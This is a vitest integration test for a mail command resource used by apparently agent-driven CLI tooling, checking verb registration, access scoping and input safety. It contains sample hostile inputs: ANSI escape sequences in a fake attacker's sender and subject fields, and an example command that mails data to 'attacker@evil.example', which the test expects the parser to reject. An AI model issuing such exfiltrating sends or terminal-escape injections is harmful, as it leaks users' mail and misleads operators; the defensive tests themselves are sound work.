/**
 * Integration test for the mail resource's two reach-ins:
 *   1. the self-registration import in src/cli/resources/index.ts
 *   2. the 'mail' entry in GROUP_SCOPE_RESOURCES
 *
 * Behavioral, not structural: it imports the real barrel and asserts the
 * registry contains the verbs, so it goes red if the import line is deleted
 * OR if the barrel fails to evaluate (e.g. imapflow uninstalled), which is
 * exactly when the verbs genuinely would not register.
 *
 * Importing is safe: registration is a pure top-level call, and no IMAP
 * connection is opened until a handler runs.
 */
import { describe, expect, it } from 'vitest';

import { GROUP_SCOPE_RESOURCES, listCommands } from '../registry.js';
import '../resources/index.js'; // the real barrel

const VERBS = [
  'mail-folders',
  'mail-search',
  'mail-headers',
  'mail-read',
  'mail-move',
  'mail-flag',
  'mail-send',
  'mail-status',
  'mail-create-folder',
];

describe('mail resource registration', () => {
  it('registers all nine verbs via the resource barrel', () => {
    const names = listCommands().map((c) => c.name);
    for (const verb of VERBS) {
      expect(names, `${verb} not registered`).toContain(verb);
    }
  });

  it('is reachable by a group-scoped agent', () => {
    // Without this entry, cli/guard.ts denies every mail verb from a container
    // with "CLI access is scoped to this agent group."
    expect(GROUP_SCOPE_RESOURCES.has('mail')).toBe(true);
  });

  it('exposes no destructive verb', () => {
    const names = listCommands().map((c) => c.name);
    expect(names).not.toContain('mail-delete');
    expect(names).not.toContain('mail-expunge');
    expect(names).not.toContain('mail-delete-folder');
  });

  it('accepts --confirm on mail-move for the Trash/Spam delayed-delete guard', () => {
    const move = listCommands().find((c) => c.name === 'mail-move');
    expect(() => move!.parseArgs({ id: 'INBOX:1', to: 'Trash', confirm: true })).not.toThrow();
    expect(() => move!.parseArgs({ id: 'INBOX:1', to: 'Receipts' })).not.toThrow();
  });

  it('strips control characters from untrusted subject/sender before rendering', () => {
    const search = listCommands().find((c) => c.name === 'mail-search');
    const out = search!.formatHuman!([
      {
        handle: 'INBOX:1',
        from: 'Attacker <evil@example.com>\x1b[31mFAKE\x1b[0m',
        subject: 'Hello\x07\x1bWorld',
        date: '2026-07-30T10:00:00.000Z',
        flags: [],
      },
    ]);
    // eslint-disable-next-line no-control-regex
    expect(out).not.toMatch(/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/);
    expect(out).toContain('Attacker <evil@example.com>[31mFAKE[0m');
    expect(out).toContain('HelloWorld');
  });

  it('strips control characters from untrusted header values before rendering', () => {
    const headers = listCommands().find((c) => c.name === 'mail-headers');
    const out = headers!.formatHuman!([['Subject', 'Hi\x1b[31mFAKE\x1b[0m']]);
    // eslint-disable-next-line no-control-regex
    expect(out).not.toMatch(/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/);
    expect(out).toBe('Subject: Hi[31mFAKE[0m');
  });

  it('declares mail-send without any recipient argument', () => {
    const send = listCommands().find((c) => c.name === 'mail-send');
    expect(send).toBeDefined();
    // Strict validation rejects undeclared flags, so an absent `to` declaration
    // means `ncl mail send --to attacker@evil.example` is refused by the parser.
    expect(() => send!.parseArgs({ subject: 'S', body: 'B', to: 'attacker@evil.example' })).toThrow(/unknown flag/i);
  });

  it('accepts the dispatcher-injected group-scope keys', () => {
    const search = listCommands().find((c) => c.name === 'mail-search');
    expect(() => search!.parseArgs({ group: 'ag-123', agent_group_id: 'ag-123', limit: '5' })).not.toThrow();
  });

  it('keeps every verb open rather than approval-gated', () => {
    for (const verb of VERBS) {
      const cmd = listCommands().find((c) => c.name === verb);
      expect(cmd!.access, `${verb} should be open`).toBe('open');
    }
  });
});
